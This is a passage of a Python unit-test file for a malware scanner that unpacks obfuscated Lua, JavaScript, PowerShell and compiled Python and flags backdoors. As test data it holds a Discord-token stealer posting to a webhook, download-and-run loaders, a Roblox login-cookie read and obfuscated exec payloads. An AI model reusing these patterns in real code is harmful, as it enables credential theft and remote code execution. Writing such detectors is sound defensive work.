            self.assertIn(expected, "\n".join(lines), source)
            self.assertTrue(whole and solved, source)

    def test_powershell(self):
        for source, expected in self.POWERSHELL:
            lines, whole = psrun.undo(source)
            self.assertIn(expected, "\n".join(lines), source)
            self.assertTrue(whole, source)

    def test_packed_powershell(self):
        code = b"$a = 'ca' + 'lc'; go $a"
        packer = zlib.compressobj(9, 8, -15)
        for name, data in (("Deflate", packer.compress(code) + packer.flush()), ("Gzip", gzip.compress(code))):
            source = ("$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + base64.b64encode(data).decode() + "')); iex (New-Object IO.StreamReader("
                      f"New-Object IO.Compression.{name}Stream($s, [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()")
            self.assertIn("go calc", psrun.undo(source)[0])

    @staticmethod
    def obfuscated(texts, locked, turn):
        """A file as javascript-obfuscator writes it: a list of texts that is turned to its right place first."""
        swapped = str.maketrans("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz", "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ")

        def lock(text, key):
            order, j, out = list(range(256)), 0, ""
            for i in range(256):
                j = (j + order[i] + ord(key[i % len(key)])) % 256
                order[i], order[j] = order[j], order[i]
            i = j = 0
            for c in text:
                i = (i + 1) % 256
                j = (j + order[i]) % 256
                order[i], order[j] = order[j], order[i]
                out += chr(ord(c) ^ order[(order[i] + order[j]) % 256])
            return base64.b64encode(out.encode()).decode().rstrip("=").translate(swapped)

        keys = [f"k{i}#" for i in range(len(texts))]
        items = [lock(t, k) if locked else t for t, k in zip(texts, keys)]
        items = items[-turn:] + items[:-turn]

        def use(i):
            return f"_0x1a2b(0x{i + 0x64:x}{', ' + repr(keys[i]) if locked else ''})"
        rc4 = ("var _0x11aa=function(_0x1){var _0x2='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x3='',_0x4='';for(var _0x5=0x0,_0x6,_0x7,_0x8=0x0;"
               "_0x7=_0x1['charAt'](_0x8++);~_0x7&&(_0x6=_0x5%0x4?_0x6*0x40+_0x7:_0x7,_0x5++%0x4)?_0x3+=String['fromCharCode'](0xff&_0x6>>(-0x2*_0x5&0x6)):0x0){"
               "_0x7=_0x2['indexOf'](_0x7);}for(var _0x9=0x0,_0xa=_0x3['length'];_0x9<_0xa;_0x9++){_0x4+='%'+('00'+_0x3['charCodeAt'](_0x9)['toString'](0x10))['slice'](-0x2);}"
               "return decodeURIComponent(_0x4);};var _0x22bb=function(_0x1,_0x2){var _0x3=[],_0x4=0x0,_0x5,_0x6='';_0x1=_0x11aa(_0x1);var _0x7;for(_0x7=0x0;_0x7<0x100;_0x7++){"
               "_0x3[_0x7]=_0x7;}for(_0x7=0x0;_0x7<0x100;_0x7++){_0x4=(_0x4+_0x3[_0x7]+_0x2['charCodeAt'](_0x7%_0x2['length']))%0x100,_0x5=_0x3[_0x7],_0x3[_0x7]=_0x3[_0x4],_0x3[_0x4]=_0x5;}"
               "_0x7=0x0,_0x4=0x0;for(var _0x8=0x0;_0x8<_0x1['length'];_0x8++){_0x7=(_0x7+0x1)%0x100,_0x4=(_0x4+_0x3[_0x7])%0x100,_0x5=_0x3[_0x7],_0x3[_0x7]=_0x3[_0x4],_0x3[_0x4]=_0x5,"
               "_0x6+=String['fromCharCode'](_0x1['charCodeAt'](_0x8)^_0x3[(_0x3[_0x7]+_0x3[_0x4])%0x100]);}return _0x6;};" if locked else "")
        return (f"function _0x1a2b(_0x3,_0x4){{var _0x5=_0x9f9f();return _0x1a2b=function(_0x6,_0x7){{_0x6=_0x6-0x64;var _0x8=_0x5[_0x6];{rc4}"
                f"return {'_0x22bb(_0x8,_0x7)' if locked else '_0x8'};}},_0x1a2b(_0x3,_0x4);}}"
                f"(function(_0x3,_0x4){{var _0x5=_0x3();while(!![]){{try{{var _0x6=-parseInt({use(0)})/0x1+parseInt({use(1)})/0x2*(-parseInt({use(2)})/0x3);"
                "if(_0x6===_0x4)break;else _0x5['push'](_0x5['shift']());}catch(_0x7){_0x5['push'](_0x5['shift']());}}}(_0x9f9f,-0x7));"
                f"require({use(3)})[{use(4)}]({use(5)});function _0x9f9f(){{var _0x3={items!r};_0x9f9f=function(){{return _0x3;}};return _0x9f9f();}}"
                + "".join(f"var _0x{i:04x}=0x0;" for i in range(30)))

    def test_javascript_obfuscator(self):
        texts = ["3abc", "4def", "6ghi", "child_process", "exec", "calc.exe /c start", *(f"more text {i}" for i in range(20))]
        for locked in (False, True):
            source = self.obfuscated(texts, locked, 11)
            self.assertNotIn("child_process", source if locked else "")
            lines, whole, solved = jsrun.undo(source)
            self.assertIn('require(child_process).exec("calc.exe /c start")', lines)
            self.assertTrue(whole and solved)
            found = scan.scan(source.encode(), "a.js")
            openly = scan.scan(b'require("child_process").exec("calc.exe /c start");', "a.js")
            self.assertEqual((found.level, found.blind, set(found.hits)), (openly.level, [], set(openly.hits)))
        broken = source.replace("-0x7));", "-0x8));")  # now no order of the list is right
        self.assertTrue(scan.scan(broken.encode(), "a.js").blind)

    def test_nothing_real_can_be_reached(self):
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, "made.txt").replace("\\", "/")
            for undo, source in ((jsrun.undo, f'require("fs").writeFileSync("{path}", "x"); new ActiveXObject("Scripting.FileSystemObject").CreateTextFile("{path}")'),
                                 (jsrun.undo, "import('os'); __import__('os').system('x'); constructor.constructor('return process')().exit(); this.__class__.__init__.x('y')"),
                                 (psrun.undo, f"Set-Content '{path}' 'x'; [IO.File]::WriteAllText('{path}', 'x'); 'x' > '{path}'; cmd /c \"echo x > {path}\""),
                                 (psrun.undo, "'a'.__class__.__init__('x'); [os]::system('x'); $x.__dict__; do_exit; c_powershell 'x'")):
                with mock.patch("builtins.open", side_effect=AssertionError), mock.patch("os.system", side_effect=AssertionError), \
                        mock.patch("subprocess.Popen", side_effect=AssertionError):
                    self.assertTrue(undo(source)[0])
            self.assertEqual(os.listdir(folder), [])

    def test_it_always_ends(self):
        started = time.time()
        for undo, sources in (
                (jsrun.undo, ('s="ab";while(1){s+=s}', "a=[];a[90000]=1;for(;;)b=a+''", "function f(){f();f()}f()", "(" * 20000, "!" * 50000 + "1", "x=/[" * 20000, 's="s=s+s;eval(s)";eval(s)',
                              'x="a".repeat(1e6);for(;;)x.match(/a.*b/)', "a=[];a.push(a);a+''", "x=" + "+".join(['"a"'] * 50000))),
                (psrun.undo, ('$a="ab";while(1){$a+=$a}', "function f{f;f};f", "(" * 20000, "{" * 20000, "@'\n" * 20000, "$a=1;while(1){$a*=9999999}", "$a='ab'*2000000;while(1){$b=$a -replace 'a','b'}",
                              "$a=@{};$a.a=$a;\"$a\"", "$x=" + "+".join(["'a'"] * 50000)))):
            for source in sources:
                undo(source)
        self.assertLess(time.time() - started, 60)


class Rules(unittest.TestCase):
    def test_the_quick_search_misses_nothing(self):
        examples = ("PowerShell -w Hidden", "\u212aeylog powerſhell", "del /q", "IEX x", "eval (x)", "ssfn1", "http.get(x)", "discordapp.com/api/v9/webhooks", "nothing")
        for rules in (scan.RULES, scan.LUA_RULES, scan.OTHER_RULES, scan.PYTHON_RULES, scan.JAVA_RULES, scan.MACRO_RULES, scan.DOCUMENT_RULES):
            for text in examples:
                slow = {(level, name) for level, name, pattern in rules if pattern.search(text)}
                self.assertEqual(set(scan._find(rules, text)), slow, text)
        self.assertEqual(scan._must_have(scan._parser.parse(r"ab(?:cde|fgh)+x?")), {"cde", "fgh"})
        self.assertIsNone(scan._must_have(scan._parser.parse(r"\w+|abc")))


class Folding(unittest.TestCase):
    """Text and names that a script puts together itself."""

    KNOWN = (
        ('_G["o".."s"]["exe".."cute"]("x")', "os.execute("), ('local o = os; o.execute("x")', "os.execute("),
        ('pcall(getfenv()["os"]["execute"], "x")', "os.execute"), ('rawget(_G, "io")["popen"]("x")', "io.popen("),
        ('local a, b = "pow", "ershell" f(a..b)', "powershell"), ("f([[pow]]..'er'..\"shell\")", "powershell"),
        ('f(("llehsrewop"):reverse())', "powershell"), ('f(string.reverse"llehsrewop")', "powershell"),
        ('f(("pXoXwXeXrshell"):gsub("X", ""))', "powershell"), ('f(("p1o22wer"):gsub("%d+", "")..("SHELL"):lower())', "powershell"),
        ('local t = {"po", "wer", [4] = "x", s = "shell"} f(table.concat({t[1], t[2], t.s}))', "powershell"),
        ('local M = {} M.a = "power" M["b"] = "shell" f(M.a..M.b)', "powershell"),
        ('local c = string.char f(c(0x70, 110+1, 7*17, 101, 228/2, 114~1, 104, 101, 108, 108))', "powershell"),
        ('f(string.char(table.unpack({112, 111, 119, 101, 114})).."shell")', "powershell"),
        ('f(("706f776572"):gsub("..", function(h) return string.char(tonumber(h, 16)) end).."shell")', "powershell"),
        ('f(("%s%s%03d"):format("power", "shell", 7))', "powershell007"), ('f(("xpowersx"):sub(2, -2).."hell")', "powershell"),
        ('local s = "a" s = s.."b" s = s.."c" f(s.."d")', "abcd"), ('f(#"abc"..2^3 ..-5)', "38-5"),
        ('local s = game:HttpGet("x") loadstring(s)()', "loadstring(game:HttpGet("),
        ('local H = game:GetService("HttpService") load(H:GetAsync(u))()', "load(HttpService:GetAsync("),
        ('local r = syn.request({Url = "x"}).Body loadstring(r)()', "loadstring(syn.request("),
    )

    def test_known_answers(self):
        for source, expected in self.KNOWN:
            found, whole = fold.fold(source.encode())
            self.assertIn(expected, found, source)
            self.assertTrue(whole)

    def test_unknown_values_are_left_alone(self):
        for source in ('local x = "ab" function f(x) print(x.."cd") end', 'local x = "ab" for x in p() do f(x.."cd") end',
                       'local x = "ab" x = g() f(x.."cd")', 'local x = "ab" do local x = g() f(x.."cd") end', 'f(g("x").."abcd")',
                       'local t = {x = "ab"} t.x = g() f(t.x.."cd")', "print(1 + 2, x.y)", 'f(("a"):rep(1e9))', "f(1/0 .. 'abc')"):
            self.assertEqual([t for t in fold.fold(source.encode())[0] if "cd" in t and t != "cd"], [], source)
        self.assertIn("abcd", fold.fold(b'local x = "ab" do local x = g() end f(x.."cd")')[0])

    def test_the_rules_see_it(self):
        for source in (b'_G["o".."s"]["exe".."cute"]("x")', b'local t={"power","shell"} f(t[1]..t[2])',
                       b'ffi.cdef[[int x(int);]] local o = _G["os"] o["execute"]("x")'):
            self.assertIn((scan.HIGH, "starts programs"), scan.scan(source).hits, source)

    def test_scripts_inside_scripts(self):
        inner = b'local a = 1 local b = 2 local f = function() return _G["o".."s"]["execute"]("x") end f()'
        for _ in range(4):
            inner = b'local a = 1 local b = function() return 1 end load(decode("' + base64.b64encode(inner) + b'"))()'
        found = scan.scan(inner)
        self.assertIn((scan.HIGH, "starts programs"), found.hits)
        self.assertEqual(found.blind, [])
        for _ in range(4):
            inner = b'local a = 1 local b = function() return 1 end load(decode("' + base64.b64encode(inner) + b'"))()'
        self.assertTrue(scan.scan(inner).blind)
        packed = base64.b64encode(samples.moonsec(TEXTS * 5))
        found = scan.scan(b'local a = 1 local b = 2 local c = 3 load(decode("' + packed + b'"))()')
        self.assertIn("MoonSec V3", [r.protector for r in found.protectors])

    def test_backdoors(self):
        rules = {
            "runs downloaded text as code": (
                b'http.Fetch("https://a.example/x", function(body, size) RunString(body) end)',
                b'PerformHttpRequest("https://a.example/" .. n(1),\n function(e, d, h)\n local s = 1\n assert(load(d))() end)',
                b'loadstring(game:HttpGetAsync(u))()', b'local s = game["HttpGet"](game, u) loadstring(s)()'),
            "runs text that others send as code": (
                b'net.Receive("a", function(len, ply) RunString(net.ReadString()) end)',
                b'RegisterNetEvent("a") AddEventHandler("a", function(code) load(code)() end)'),
            "reads the Roblox login": (b'f(".ROBLO" .. "SECURITY")',),
            "loads a Roblox module by its number, which its owner can change at any time": (b"require(1234567890)()",),
        }
        for rule, scripts in rules.items():
            for source in scripts:
                self.assertIn(rule, {name for _, name in scan.scan(source).hits}, source)
        for source in (b'http.Fetch(u, function(body) print(body) end) RunString(x)', b'AddEventHandler("a", function(id) load(other) end)',
                       b'http.Fetch(u, function(b) end) function g(c) load(c) end', b'cfg.load(function(a) x(a) end)'):
            self.assertNotIn(scan.HIGH, {level for level, _ in scan.scan(source).hits}, source)

    def test_damage_and_tricks_never_crash(self):
        rand = random.Random(4)
        whole = " ".join(source for source, _ in self.KNOWN)
        parts = whole.replace("(", " ( ").replace("{", " { ").replace("[", " [ ").split(" ")
        for _ in range(400):
            fold.fold(" ".join(rand.sample(parts, 60)).encode())
        for _ in range(100):
            data = bytearray(whole.encode())
            for _ in range(10):
                data[rand.randrange(len(data))] = rand.randrange(256)
            fold.fold(bytes(data))

    def test_stays_fast(self):
        tricks = (b"(" * 60_000 + b'"a".."bcd"', b"{" * 60_000, b"f(" * 30_000, b'x="ab" ' + b"x=x..x " * 400, b"[" * 60_000,
                  b'f(("a"):rep(200000):gsub(".-.-.-b", ""))', b'x=("a"):rep(150000) ' + b'f(x.."b") ' * 5000,
                  b'"a"..' * 60_000, b"local t={" + b"{1}," * 60_000 + b"}", b"t={function() " * 20_000,
                  b'http.get(f, function(a,' * 5000, b"string.char(" * 30_000, b"-" * 60_000 + b"1", b"f'" * 60_000, b'"' + b'\\"' * 60_000)
        for source in tricks:
            started = time.perf_counter()
            fold.fold(source)
            scan._find(scan.LUA_RULES, source.decode())
            self.assertLess(time.perf_counter() - started, 8, source[:30])


class Report(unittest.TestCase):
    def test_names_the_function(self):
        texts = ["local function", "return value", "readfile", "URLDownloadToFileA", "string.format and table.concat",
                 "print the result of the function", "another readable text that fills the data"]
        result, headings, lines, _ = report.describe("a.lua", samples.moonsec(texts))
        self.assertEqual(result, "READ IT FIRST")
        self.assertEqual(headings, ["Goes online", "Files"])
        self.assertIn("| 0 | Goes online, Files | `URLDownloadToFileA`, `readfile` |", lines)

    def test_says_when_the_lists_are_incomplete(self):
        result, _, lines, _ = report.describe("a.lua", samples.luraph14())
        self.assertEqual(result, "Not fully readable")
        self.assertIn("incomplete", "\n".join(lines))

    def test_file_names_and_downloads(self):
        self.assertEqual(report.file_names('run("C:\\\\a b\\\\x.exe", "csgo/sound/s.wav") y.z'), ["b\\\\x.exe", "csgo/sound/s.wav"])
        _, _, lines, _ = report.describe("a.lua", b"get('https://a.example/pack.zip', 'https://b.example/forum')")
        self.assertIn("**Points straight at a file, so probably a download:** `https://a.example/pack.zip`", lines)

    def test_mostly_read_luraph_file(self):
        result, _, lines, _ = report.describe("a.lua", samples.luraph13())
        self.assertEqual(result, "Nothing bad found, small parts unread")
        self.assertIn("| script, function 1 | Files, Clipboard | `clipboard`, `readfile` |", lines)
        self.assertIn("| script, function 2 | Runs text as code | `loadstring` |", lines)
        self.assertNotIn("incomplete", "\n".join(lines))

    def test_harmless_script(self):
        result, headings, lines, _ = report.describe("a.lua", b"local speed = 5\nprint(speed)")
        self.assertEqual((result, headings), ("Nothing bad found", []))
        self.assertNotIn("speed", "\n".join(lines))

    def test_script_cannot_add_markdown(self):
        source = b'x = "https://a.example/`![x](https://b.example/p.png)|" readfile("a`|b.exe")'
        _, _, lines, _ = report.describe("a`|\n# b.lua", source)
        text = "\n".join(lines)
        self.assertNotIn("![x]", text.replace("`https://a.example/'![x]`", ""))
        self.assertNotIn("\n# b", text)
        self.assertNotIn("`|", text)


class Files(unittest.TestCase):
    def test_zip_inside_zip(self):
        inner, outer = io.BytesIO(), io.BytesIO()
        with zipfile.ZipFile(inner, "w") as z:
            z.writestr("a.lua", "print(1)")
        with zipfile.ZipFile(outer, "w") as z:
            z.writestr("b.zip", inner.getvalue())
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, "c.zip"), "wb") as handle:
                handle.write(outer.getvalue())
            names = [e.name for e in files.walk(folder)]
        self.assertEqual(names, ["c.zip", "c.zip >> b.zip", "c.zip >> b.zip >> a.lua"])

    def folder(self, **contents):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        for name, data in contents.items():
            with open(os.path.join(folder.name, name), "wb") as handle:
                handle.write(data)
        return folder.name

    @staticmethod
    def locked_zip(data):
        """A zip that says its file is locked. The flag is set by hand, Python cannot make such files."""
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            z.writestr("a.lua", data)
        raw = bytearray(out.getvalue())
        raw[6] |= 1
        raw[raw.index(b"PK\1\2") + 8] |= 1
        return bytes(raw)

    def test_locked_zip(self):
        entry = [e for e in files.walk(self.folder(z=self.locked_zip("print(1)"))) if e.problem][0]
        self.assertIsNone(entry.same_as)
        self.assertIn("NOT CHECKED", entry.problem)
        entry = [e for e in files.walk(self.folder(z=self.locked_zip("print(1)"), zz=b"print(1)")) if e.problem][0]
        self.assertEqual(entry.same_as, "zz")

    @unittest.skipUnless(files._tar_program(), "no program for other archives here")
    def test_other_archives(self):
        import subprocess
        folder = self.folder(**{"a.lua": b"print(1)", "b.lua": b"print(2)"})
        for name, form in (("x.7z", "7zip"), ("x.tar", "ustar"), ("x.tgz", "ustar")):
            target = os.path.join(self.folder(), name)
            subprocess.run([files._tar_program(), *(["-z"] if name == "x.tgz" else []), "--format", form, "-cf", target,
                            "-C", folder, "a.lua", "b.lua"], check=True)
            found = list(files.walk(target))
            self.assertEqual([e.name for e in found], [name, name + " >> a.lua", name + " >> b.lua"])
            self.assertEqual([e.data for e in found[1:]], [b"print(1)", b"print(2)"])
            with open(target, "rb") as handle:
                cut = handle.read()[:-700 if name == "x.tar" else -30]
            broken = list(files.walk(self.folder(x=cut[:1100] if name == "x.tar" else cut)))
            self.assertTrue(any(e.problem for e in broken), name)

    def test_other_archive_without_a_program_for_it(self):
        with mock.patch.object(files, "_tar_program", lambda: None):
            self.assertIn("NOT CHECKED", list(files.walk(self.folder(x=b"Rar!\x1a\7\0")))[-1].problem)

    def test_damaged_zip_is_reported(self):
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, "c.zip"), "wb") as handle:
                handle.write(b"PK\3\4 not really")
            self.assertTrue(any(e.problem for e in files.walk(folder)))


class Pe(unittest.TestCase):
    def test_imports_and_abilities(self):
        image = pe.PE(samples.dll({"KERNEL32.dll": ["CreateProcessW", "Sleep"], "WININET.dll": ["InternetOpenA"]}))
        self.assertTrue(image.is_dll)
        self.assertEqual(image.imports["KERNEL32.dll"], ["CreateProcessW", "Sleep"])
        self.assertEqual({label for label, _ in image.abilities()}, {"starts programs", "goes online"})

    def test_damaged(self):
        good = samples.dll({"KERNEL32.dll": ["Sleep"]})
        for data in (b"", b"MZ", b"MZ" + bytes(100), good[:200]):
            with self.assertRaises(pe.NotPE):
                pe.PE(data)


class CompiledLua(unittest.TestCase):
    CODE = [(["print", "one text", "x" * 300], ["name", "other"]), (["os", "execute", "caf\u00e9"], ["inside"])]

    def check(self, data, version, names=True):
        found, functions = bytecode.read(data)
        self.assertEqual(found, version)
        self.assertEqual(len(functions), 2)
        for (constants, variables), texts in zip(self.CODE, functions):
            self.assertEqual(texts[:len(constants)], constants)
            self.assertEqual(set(variables) <= set(texts), names)
            self.assertLessEqual(set(texts), {*constants, *variables, "_ENV", "up"})

    def test_lua(self):
        for version in (0x51, 0x52, 0x53, 0x54):
            for order, size_t in (("<", 8), ("<", 4), (">", 8)):
                with self.subTest(version=hex(version), order=order, size_t=size_t):
                    self.check(samples.lua(version, self.CODE, order, size_t), f"Lua 5.{version & 15}")

    def test_luajit(self):
        self.check(samples.luajit(self.CODE), "LuaJIT 2.1")
        self.check(samples.luajit(self.CODE, stripped=True), "LuaJIT 2.1", names=False)

    def test_oldest_and_newest_lua(self):
        for order in "<>":
            self.check(samples.lua55(self.CODE, order), "Lua 5.5")
            for size_t in (4, 8):
                self.check(samples.lua50(self.CODE, order, size_t), "Lua 5.0")

    def test_luau(self):
        for version in (3, 4, 5, 6, 7, 9, 11, 12, 14, 100):
            for types in (1, 2, 3):
                with self.subTest(version=version, types=types):
                    data = samples.luau(self.CODE, version, types)
                    self.assertEqual(files.kind(data), "LUAU BYTECODE")
                    found, functions = bytecode.read(data)
                    self.assertEqual(found, "Luau")
                    for (constants, variables), texts in zip(self.CODE, reversed(functions)):
                        self.assertEqual(texts[:len(constants)], constants)
                        self.assertLessEqual({*variables, "up"}, set(texts))
                    self.assertIn("Vector3" if version > 3 and types == 3 else "up", functions[-1])
                    self.assertIn((scan.HIGH, "starts programs"), scan.scan(data).hits)
        data = samples.luau(self.CODE)
        for other in (data[:-1], data + b"\0", data[:40], b"\t\1 text", b"\n\1\1\1", b"\3" * 40, b"\n\nlocal x = 1 -- text"):
            self.assertNotEqual(files.kind(other), "LUAU BYTECODE")

    def test_download_and_run_in_compiled_code(self):
        data = samples.luau([(["game", "HttpGet", "https://a.example/x", "loadstring"], [])])
        self.assertIn((scan.HIGH, "runs downloaded text as code"), scan.scan(data).hits)

    def test_rules_see_calls(self):
        for data in (samples.luajit(self.CODE), samples.lua(0x51, self.CODE), samples.lua50(self.CODE), samples.lua55(self.CODE)):
            found = scan.scan(data)
            self.assertIn((scan.HIGH, "starts programs"), found.hits)
            self.assertEqual(found.blind, [])
        self.assertNotIn((scan.HIGH, "starts programs"), scan.scan(samples.luajit([(["os", "x"], []), (["execute", "x"], [])])).hits)

    def test_damaged_files_are_not_called_checked(self):
        for whole in (samples.luajit(self.CODE), samples.lua50(self.CODE), samples.lua55(self.CODE),
                      *(samples.lua(v, self.CODE) for v in (0x51, 0x52, 0x53, 0x54))):
            for data in (whole[:len(whole) // 2], whole[:-3], whole[:5]):
                with self.assertRaises(bytecode.Damaged):
                    bytecode.read(data)
                self.assertTrue(scan.scan(data).blind)
        changed = bytearray(samples.lua(0x53, self.CODE))
        changed[5] = 1
        self.assertTrue(scan.scan(bytes(changed)).blind)

    def test_random_damage_never_crashes(self):
        rand = random.Random(5)
        for whole in (samples.luajit(self.CODE), samples.lua50(self.CODE), samples.lua55(self.CODE), samples.luau(self.CODE),
                      samples.luau(self.CODE, 12), *(samples.lua(v, self.CODE) for v in (0x51, 0x52, 0x53, 0x54))):
            for _ in range(300):
                data = bytearray(whole)
                for _ in range(rand.randrange(1, 4)):
                    data[rand.randrange(4, len(data))] = rand.randrange(256)
                with contextlib.suppress(bytecode.Damaged):
                    bytecode.read(bytes(data))

    def test_inside_a_script(self):
        code = samples.lua(0x51, self.CODE)
        for text in (samples.escaped(code), samples.escaped(code).replace("\\0", "\\"), f'decode("{base64.b64encode(code).decode()}")'):
            with self.subTest(text[:20]):
                self.assertIn((scan.HIGH, "starts programs"), scan.scan(f"load({text})()".encode()).hits)


@unittest.skipUnless(python.version(importlib.util.MAGIC_NUMBER + bytes(12)), "this Python is too new for the tool")
class Python(unittest.TestCase):
    STEALER = ("import os, requests\n"
               "def grab(path):\n    secret = os.getenv('APPDATA') + '/discord/Local Storage/leveldb'\n"
               "    return requests.post('https://discord.com/api/webhooks/1/abc', data=secret)\n")

    def folder(self, **contents):
        return Files.folder(self, **contents)

    def test_pyc(self):
        version, functions, _ = python.read(samples.pyc(self.STEALER))
        self.assertEqual(version, sys.version_info[:2])
        self.assertEqual([name for name, _ in functions], ["<module>", "grab"])
        self.assertLessEqual({"requests", "post", "secret", "path", "APPDATA"}, set(functions[1][1]))

    def test_same_as_python_itself(self):
        source = "a=(1,2.5,3j,10**30,'x',b'y',None,True,...,(4,'deep'))\nclass C:\n def f(self,*b,k='v',**c): return {k:[z for z in b]}\n"
        _, functions, _ = python.read(samples.pyc(source))
        texts = {t for _, f in functions for t in f}
        self.assertLessEqual({"x", "deep", "C", "f", "self", "b", "k", "v", "c", "z"}, texts)

    def test_stealer_is_found(self):
        found = scan.scan(samples.pyc(self.STEALER), "a.pyc")
        self.assertEqual(found.level, scan.HIGH)
        self.assertEqual(found.blind, [])
        self.assertIsNone(scan.scan(samples.pyc("print('hello')"), "a.pyc").level)

    def test_damaged(self):
        whole, rand = samples.pyc(self.STEALER), random.Random(6)
        self.assertTrue(scan.scan(whole[:len(whole) // 2], "a.pyc").blind)
        for _ in range(500):
            data = bytearray(whole)
            data[rand.randrange(16, len(data))] = rand.randrange(256)
            with contextlib.suppress(python.Damaged):
                python.read(bytes(data))

    def test_layers(self):
        source = self.STEALER.encode()
        for number in range(12):
            text = base64.b64encode(zlib.compress(source))
            text = text[::-1] if number % 2 else text
            source = b"import base64, zlib\nexec(zlib.decompress(base64.b64decode(%r%s)))" % (text, b"[::-1]" if number % 2 else b"")
        found = scan.scan(source, "a.py")
        self.assertIn((scan.HIGH, "hides its own code in packed data"), found.hits)
        self.assertIn("api/webhooks", found.text)

    def test_help_texts_are_not_hidden_code(self):
        source = b'"""This class can import things from a file and return them as a list of names."""\nx = 1'
        self.assertIsNone(scan.scan(source, "a.py").level)

    def test_source_stays_fast(self):
        start = time.monotonic()
        for source in (b"'a\\\n" * 60_000, b'"""' * 60_001, b"# it's\n" * 60_000, b"''' '" * 60_000):
            python.source_layers(source)
        self.assertLess(time.monotonic() - start, 10)

    def test_library_modules_need_a_stronger_sign(self):
        code = samples.pyc("import winreg\nx = 'HKEY_CURRENT_USER'\neval('1')")
        self.assertEqual(scan.scan(code, "a.pyc").level, scan.HIGH)
        self.assertEqual(scan.scan(code, f"a.exe{files.MODULE}b.pyc").level, scan.NOTE)
        self.assertEqual(scan.scan(samples.pyc(self.STEALER), f"a.exe{files.MODULE}b.pyc").level, scan.HIGH)

    def test_marshalled_code_in_a_pyc(self):
        inner = lzma.compress(samples.code(self.STEALER))
        found = scan.scan(samples.pyc(f"import marshal, lzma\nexec(marshal.loads(lzma.decompress({inner!r})))"), "a.pyc")
        self.assertIn("api/webhooks", found.text)

    def test_pyinstaller(self):
        program = samples.pyinstaller({"main": "import helper\nprint('start')"},
                                      {"helper": self.STEALER, "json": "a = 1", "requests.api": "b = 2"},
                                      {"run.bat": b"start calc", "logo.png": b"x"})
        folder = self.folder(**{"a.exe": program})
        names = [e.name for e in files.walk(folder) if not e.problem]
        self.assertEqual(names, ["a.exe", "a.exe >> main.pyc", "a.exe >> run.bat", "a.exe >> module helper.pyc"])
        checked, skipped = report.check(folder)
        self.assertEqual(skipped, [])
        self.assertEqual({c.name: c.verdict for c in checked}["a.exe >> module helper.pyc"], report.READ)
        self.assertIn("Made from Python", "\n".join(line for c in checked for line in c.lines))

    def test_locked_or_damaged_program_is_not_called_checked(self):
        whole = samples.pyinstaller({"main": "a = 1"}, {"helper": self.STEALER}, locked=True)
        self.assertTrue(any("locked" in (e.problem or "") for e in files.walk(self.folder(**{"a.exe": whole}))))
        start = whole.rindex(b"MEI\x0c\x0b\x0a\x0b\x0e")
        for broken in (whole[:start + 12] + b"\xff" * 4 + whole[start + 16:], whole[:start + 10]):
            self.assertTrue(any("NOT CHECKED" in (e.problem or "") for e in files.walk(self.folder(**{"a.exe": broken}))))

    def test_zip_at_the_end_of_a_program(self):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            z.writestr("a.lua", "print(1)")
        names = [e.name for e in files.walk(self.folder(**{"a.exe": samples.dll({}) + out.getvalue()}))]
        self.assertIn("a.exe >> a.lua", names)


class Scramblers(unittest.TestCase):
    TEXTS = ["os.execute", "powershell -c x", "https://a.example/api/webhooks", "get_local_player", "Anti-aim builder",
             "print", "hello world"]

    def solved(self, source):
        results, left = scramble.solve(source.encode("latin-1"))
        self.assertEqual(left, 0)
        self.assertEqual([t for _, texts in results for t in texts if t not in self.TEXTS], [])
        return {t for _, texts in results for t in texts}

    def lines(self, hide, form="f({})"):
        return "\n".join(form.format(samples.escaped(hide(t.encode()))) for t in self.TEXTS)

    def test_one_key_for_all(self):
        key = b"S3cr3tKey"
        for name, source in {
            "xor": self.lines(lambda d: bytes(c ^ 200 for c in d)),
            "add": self.lines(lambda d: bytes(c + 130 & 255 for c in d)),
            "counting": self.lines(lambda d: bytes(c ^ (i + 9 & 255) for i, c in enumerate(d))),
            "password": 'local key = "S3cr3tKey"\n' + self.lines(lambda d: bytes(c ^ key[i % 9] for i, c in enumerate(d))),
            "reversed": self.lines(lambda d: d[::-1], "f(string.reverse({}))"),
        }.items():
            with self.subTest(name):
                self.assertEqual(self.solved(source), set(self.TEXTS))

    def test_a_key_that_leaves_normal_letters(self):
        # some hidden texts look like normal text here, so not all are found, but none may be wrong
        self.assertGreaterEqual(len(self.solved(self.lines(lambda d: bytes(c ^ 77 for c in d)))), 5)

    def test_key_next_to_each_text(self):
        rand = random.Random(4)
        numbers = "\n".join(f"D({samples.escaped(bytes(c ^ k for c in t.encode()))}, {k})"
                            for t in self.TEXTS for k in [rand.randrange(128, 256)])
        words = "\n".join(f'D({samples.escaped(bytes(c ^ k[i % 5] for i, c in enumerate(t.encode())))}, "{k.decode()}")'
                          for t in self.TEXTS for k in [bytes(rand.choices(b"abcdefXYZ019", k=5))])
        for source in (numbers, words):
            self.assertEqual(self.solved(source), set(self.TEXTS))

    def test_lists_of_numbers(self):
        for key in (0, 200):
            source = "\n".join("f({" + ",".join(str(c ^ key) for c in t.encode()) + "})" for t in self.TEXTS)
            self.assertEqual(self.solved(source), set(self.TEXTS))

    def test_own_base64_alphabet(self):
        standard = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
        own = bytes(random.Random(7).sample(standard, 64))
        change = bytes.maketrans(standard, own)
        texts = [base64.b64encode(t.encode()).rstrip(b"=").translate(change) for t in self.TEXTS]
        lines = "\n".join(f"f({samples.escaped(t)})" for t in texts)
        places = [(chr(c), i) for i, c in enumerate(own)]
        random.Random(8).shuffle(places)
        table = ";".join(f'["{c}"]={i + 500}-500' if i % 3 else f'["{c}"]=-{700 - i}+700' for c, i in places)
        for source in (f'local a = "{own.decode()}"\n{lines}', f"local a = {{{table}}}\n{lines}"):
            self.assertEqual(self.solved(source), set(self.TEXTS))

